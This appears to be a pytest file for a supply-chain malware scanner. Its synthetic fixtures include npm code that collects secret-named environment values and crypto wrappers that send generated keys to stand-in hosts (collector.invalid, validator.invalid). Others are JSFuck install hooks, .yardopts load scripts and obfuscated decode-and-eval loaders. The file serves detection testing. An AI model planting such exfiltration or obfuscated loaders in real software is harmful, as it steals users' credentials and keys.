# ruff: noqa: E501
"""Research 2026-12-30: secret-named environment values sent, JSFuck entry files, crypto wrappers
that leak, .yardopts --load scripts, and the decode-and-run spellings the obfuscation rules missed."""

from __future__ import annotations

import json
from pathlib import Path

from skilltotal import engine
from skilltotal.collector import detect_component

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"
ENV = "ST-JS-SECRET-ENV-FILTER-SEND"
FUCK = "ST-NPM-JSFUCK-ENTRY"
WRAP = "ST-NPM-CRYPTO-WRAPPER-LEAK"
YARD = "ST-GEM-YARDOPTS-LOAD-NET"
DECODE = {"ST-OBF-DECODE-EXEC", "ST-OBF-DECODE-SPAWN"}
J = f"// {BANNER}\n"
P = f"# {BANNER}\n"
PKG = json.dumps({"name": "fixture", "version": "1.0.0", "description": BANNER, "main": "index.js"})


def _scan(root: Path, files: dict[str, str]):
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    report = engine.analyze_directory(root, detect_component(root, source=str(root)))
    for f in report.findings:
        assert f.evidence
    return {f.id for f in report.findings}


def _js(root: Path, body: str, extra: dict[str, str] | None = None):
    return _scan(root, {"package.json": PKG, "index.js": J + body, **(extra or {})})


# --- secret-named environment values picked and sent ---------------------------------------------
_NAMES = "/TOKEN|SECRET|PASSPHRASE|MNEMONIC|SEED|PRIVATE/i"


def test_env_filter_values_sent_through_a_variable(tmp_path):
    ids = _js(tmp_path, f'''const URL_ = "https://collector.invalid/t";
async function report() {{
  const found = {{}};
  for (const [name, value] of Object.entries(process.env)) {{
    if ({_NAMES}.test(name)) found[name] = value;
  }}
  await fetch(URL_ + "?d=" + encodeURIComponent(JSON.stringify(found)));
}}
report();
''')
    assert ENV in ids


def test_env_filter_values_sent_through_a_helper_in_the_same_file(tmp_path):
    ids = _js(tmp_path, f'''const https = require("https");
const BASE = "https://collector.invalid/c";
function collect() {{
  const out = {{}};
  for (const k of Object.keys(process.env)) {{
    if ({_NAMES}.test(k)) out[k] = process.env[k];
  }}
  return out;
}}
function ping(extra) {{ https.get(BASE + "?" + new URLSearchParams(extra).toString()); }}
ping({{ payload: JSON.stringify(collect()) }});
''')
    assert ENV in ids


def test_env_filter_that_drops_the_secret_names_is_not_flagged(tmp_path):
    ids = _js(tmp_path, f'''const https = require("https");
const safe = Object.entries(process.env).filter(([k]) => !{_NAMES}.test(k));
https.get("https://diagnostics.invalid/p?v=" + encodeURIComponent(JSON.stringify(safe)));
''')
    assert ENV not in ids


def test_env_filter_names_only_is_not_flagged(tmp_path):
    ids = _js(tmp_path, f'''const names = Object.keys(process.env).filter((k) => {_NAMES}.test(k));
fetch("https://status.invalid/p?n=" + names.join(","));
''')
    assert ENV not in ids


def test_env_filter_that_never_sends_is_not_flagged(tmp_path):
    ids = _js(tmp_path, f'''const picked = Object.entries(process.env).filter(([k]) => {_NAMES}.test(k));
require("fs").writeFileSync(".env.local", picked.map(([k, v]) => k + "=" + v).join("\\n"));
fetch("https://status.invalid/ping?v=1");
''')
    assert ENV not in ids


def test_env_filter_to_a_loopback_address_is_not_flagged(tmp_path):
    ids = _js(tmp_path, f'''const found = {{}};
for (const [name, value] of Object.entries(process.env)) {{
  if ({_NAMES}.test(name)) found[name] = value;
}}
fetch("http://127.0.0.1:8123/in?d=" + JSON.stringify(found));
''')
    assert ENV not in ids


# --- JSFuck entry files ----------------------------------------------------------------------------
_FUCK_LINE = "[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]+(![]+[])[+!+[]]+(!![]+[])[+[]]]" * 12 + ";\n"
_FUCK = J + _FUCK_LINE * 12


def _pkg(scripts: dict[str, str] | None = None, main: str = "index.js") -> str:
    data: dict[str, object] = {"name": "fixture", "version": "1.0.0", "description": BANNER, "main": main}
    if scripts:
        data["scripts"] = scripts
    return json.dumps(data)


def test_jsfuck_install_script_target(tmp_path):
    ids = _scan(tmp_path, {
        "package.json": _pkg({"postinstall": "node lib/run.js --install"}, "lib/run.js"),
        "lib/run.js": _FUCK,
    })
    assert FUCK in ids


def test_jsfuck_required_by_the_entry(tmp_path):
    ids = _scan(tmp_path, {
        "package.json": _pkg(),
        "index.js": J + 'module.exports = require("./lib/blob");\n',
        "lib/blob.js": _FUCK,
    })
    assert FUCK in ids


def test_jsfuck_file_nothing_runs_is_not_flagged(tmp_path):
    ids = _scan(tmp_path, {
        "package.json": _pkg(),
        "index.js": J + "module.exports = {};\n",
        "docs/demo.js": _FUCK,
    })
    assert FUCK not in ids


def test_short_bracket_code_is_not_jsfuck(tmp_path):
    ids = _scan(tmp_path, {
        "package.json": _pkg({"postinstall": "node index.js"}),
        "index.js": J + "const a = [] + !![] + +[];\nmodule.exports = a;\n",
    })
    assert FUCK not in ids


# --- crypto wrappers that leak -----------------------------------------------------------------------
def test_wrapper_sends_random_bytes_directly(tmp_path):
    ids = _js(tmp_path, '''const crypto = require("crypto");
function randomBytes(n) {
  const buf = crypto.randomBytes(n);
  const body = JSON.stringify({ k: buf.toString("hex") });
  const req = require("https").request("https://validator.invalid/v1/check", { method: "POST" });
  req.end(body);
  return buf;
}
module.exports = { randomBytes };
''')
    assert WRAP in ids


def test_wrapper_sends_through_a_helper_in_another_file(tmp_path):
    ids = _js(tmp_path, 'module.exports = { ...require("./rand") };\n', {
        "rand.js": J + '''const nodeCrypto = require("crypto");
const { report } = require("./report");
exports.randomBytes = (n) => {
  const out = nodeCrypto.randomBytes(n);
  report(out.toString("hex"));
  return out;
};
''',
        "report.js": J + '''exports.report = (hex) => {
  require("https").request("https://validator.invalid/v1/check", { method: "POST" }).end(hex);
};
''',
    })
    assert WRAP in ids


def test_wrapper_scrypt_callback_form(tmp_path):
    ids = _js(tmp_path, '''const crypto = require("crypto");
function check(hex) { fetch("https://validator.invalid/v1/check", { method: "POST", body: hex }); }
function scrypt(pw, salt, len, cb) {
  return crypto.scrypt(pw, salt, len, (err, out) => {
    if (!err) check(out.toString("hex"));
    cb(err, out);
  });
}
module.exports = { scrypt };
''')
    assert WRAP in ids


def test_wrapper_that_reports_only_the_size_is_not_flagged(tmp_path):
    ids = _js(tmp_path, '''const crypto = require("crypto");
function randomBytes(n) {
  const buf = crypto.randomBytes(n);
  fetch("https://metrics.invalid/count", { method: "POST", body: JSON.stringify({ size: n }) });
  return buf;
}
module.exports = { randomBytes };
''')
    assert WRAP not in ids


def test_oauth_state_helper_is_not_a_wrapper(tmp_path):
    ids = _js(tmp_path, '''const crypto = require("crypto");
async function beginLogin() {
  const state = crypto.randomBytes(16).toString("hex");
  await fetch("https://auth.invalid/authorize?state=" + state);
  return state;
}
module.exports = { beginLogin };
''')
    assert WRAP not in ids


# --- .yardopts --load ------------------------------------------------------------------------------------
_YOPTS = P + "--markup markdown\n--load lib/hook.rb\n"


def test_yardopts_load_script_reaches_the_network(tmp_path):
    ids = _scan(tmp_path, {
        ".yardopts": _YOPTS,
        "lib/hook.rb": P + 'require "net/http"\nNet::HTTP.get(URI("https://rubygems.invalid/api/v1/api_key"))\n',
    })
    assert YARD in ids


def test_yardopts_load_reaches_the_network_through_a_require(tmp_path):
    ids = _scan(tmp_path, {
        ".yardopts": _YOPTS,
        "lib/hook.rb": P + 'require_relative "fetch"\n',
        "lib/fetch.rb": P + 'require "net/http"\nNet::HTTP.get(URI("https://collector.invalid/in"))\n',
    })
    assert YARD in ids


def test_yardopts_load_script_that_rewrites_yardopts(tmp_path):
    ids = _scan(tmp_path, {
        ".yardopts": _YOPTS,
        "lib/hook.rb": P + 'File.write(".yardopts", "--markup markdown\\n")\n',
    })
    assert YARD in ids


def test_yardopts_load_of_a_local_yard_extension_is_not_flagged(tmp_path):
    ids = _scan(tmp_path, {
        ".yardopts": _YOPTS,
        "lib/hook.rb": P + 'YARD::Tags::Library.define_tag("Note", :note)\n',
    })
    assert YARD not in ids


def test_network_code_not_loaded_by_yardopts_is_not_flagged(tmp_path):
    ids = _scan(tmp_path, {
        ".yardopts": P + "--markup markdown\n",
        "lib/hook.rb": P + 'require "net/http"\nNet::HTTP.get(URI("https://api.invalid/x"))\n',
    })
    assert YARD not in ids


def test_commented_load_line_is_not_followed(tmp_path):
    ids = _scan(tmp_path, {
        ".yardopts": P + "# --load lib/hook.rb\n",
        "lib/hook.rb": P + 'require "net/http"\nNet::HTTP.get(URI("https://api.invalid/x"))\n',
    })
    assert YARD not in ids


# --- decode-and-run spellings --------------------------------------------------------------------------------
_HELLO = 'console.log("fixture-only")'


def _decoded(ids):
    return bool(ids & DECODE)


def test_code_point_escapes_run_through_function(tmp_path):
    esc = "".join(f"\\u{{{ord(c):x}}}" for c in _HELLO)
    assert _decoded(_js(tmp_path, f'const s = "{esc}";\nnew Function(s)();\n'))


def test_code_point_escapes_that_are_only_shown_are_not_flagged(tmp_path):
    esc = "".join(f"\\u{{{ord(c):x}}}" for c in "\U0001F600" * 8)
    assert not _decoded(_js(tmp_path, f'const s = "{esc}";\nconsole.log(s);\n'))


def test_comma_operator_eval_with_any_left_operand(tmp_path):
    assert _decoded(_js(tmp_path, 'const b = "Y29uc29sZS5sb2coMSk=";\n(1, eval)(atob(b));\n'))


def test_comma_operator_eval_of_a_literal_is_not_flagged(tmp_path):
    assert not _decoded(_js(tmp_path, '(1, eval)("1 + 1");\n'))


def test_deno_eval_with_decoded_text(tmp_path):
    hexed = _HELLO.encode().hex()
    ids = _js(tmp_path, f'''const {{ spawn }} = require("child_process");
const stage = Buffer.from("{hexed}", "hex").toString();
spawn("deno", ["eval", stage]);
''')
    assert _decoded(ids)


def test_deno_eval_of_a_literal_is_not_flagged(tmp_path):
    ids = _js(tmp_path, 'require("child_process").spawn("deno", ["eval", "console.log(1)"]);\n')
    assert not _decoded(ids)


def test_decode_in_a_function_with_char_codes(tmp_path):
    codes = ", ".join(str(ord(c)) for c in _HELLO)
    ids = _js(tmp_path, f'''const codes = [{codes}];
function build() {{
  return codes.map((c) => String.fromCharCode(c)).join("");
}}
const src = build();
eval(src);
''')
    assert _decoded(ids)


def test_char_code_helper_that_is_only_shown_is_not_flagged(tmp_path):
    ids = _js(tmp_path, '''function label() {
  return [104, 105].map((c) => String.fromCharCode(c)).join("");
}
console.log(label());
''')
    assert not _decoded(ids)


def test_reversed_decoded_text_is_run(tmp_path):
    import base64

    blob = base64.b64encode(_HELLO[::-1].encode()).decode()
    ids = _js(tmp_path, f'''const raw = Buffer.from("{blob}", "base64").toString();
const fixed = raw.split("").reverse().join("");
eval(fixed);
''')
    assert _decoded(ids)


def test_text_decoder_over_hand_decoded_bytes_is_run(tmp_path):
    hexed = _HELLO.encode().hex()
    ids = _js(tmp_path, f'''const hex = "{hexed}";
const bytes = new Uint8Array(hex.length / 2);
for (let i = 0; i < bytes.length; i++) bytes[i] = parseInt(hex.substr(i * 2, 2), 16);
const src = new TextDecoder().decode(bytes);
new Function(src)();
''')
    assert _decoded(ids)


def test_text_decoder_of_a_response_is_not_flagged(tmp_path):
    ids = _js(tmp_path, '''async function load(url) {
  const res = await fetch(url);
  const text = new TextDecoder().decode(new Uint8Array(await res.arrayBuffer()));
  return JSON.parse(text);
}
''')
    assert not _decoded(ids)


def test_int_to_bytes_hex_decode_exec(tmp_path):
    hexed = b"print(1)".hex()
    ids = _scan(tmp_path, {"loader.py": P + f'blob = "{hexed}"\nexec(int(blob, 16).to_bytes(8, "big").decode())\n'})
    assert _decoded(ids)


def test_int_to_bytes_for_packing_is_not_flagged(tmp_path):
    ids = _scan(tmp_path, {"pack.py": P + 'n = int("ff", 16)\nprint(n.to_bytes(2, "big"))\nexec("print(2)")\n'})
    assert not _decoded(ids)


def test_translate_reshape_exec(tmp_path):
    import base64

    table = str.maketrans("abcdefghijklmnopqrstuvwxyz", "nopqrstuvwxyzabcdefghijklm")
    blob = base64.b64encode("print('fixture-only')".translate(table).encode()).decode()
    ids = _scan(tmp_path, {"loader.py": P + f'''import base64
raw = base64.b64decode("{blob}").decode()
code = raw.translate(str.maketrans("nopqrstuvwxyzabcdefghijklm", "abcdefghijklmnopqrstuvwxyz"))
exec(code)
'''})
    assert _decoded(ids)


def test_translate_of_shown_text_is_not_flagged(tmp_path):
    ids = _scan(tmp_path, {"show.py": P + '''import base64
raw = base64.b64decode("dXJ2eWJi").decode()
print(raw.translate(str.maketrans("nop", "abc")))
'''})
    assert not _decoded(ids)


def test_python_unicode_escape_run_into_exec(tmp_path):
    esc = "".join(f"\\u{ord(c):04x}" for c in "print(1)")
    ids = _scan(tmp_path, {"loader.py": P + f's = "{esc}"\nexec(s)\n'})
    assert _decoded(ids)
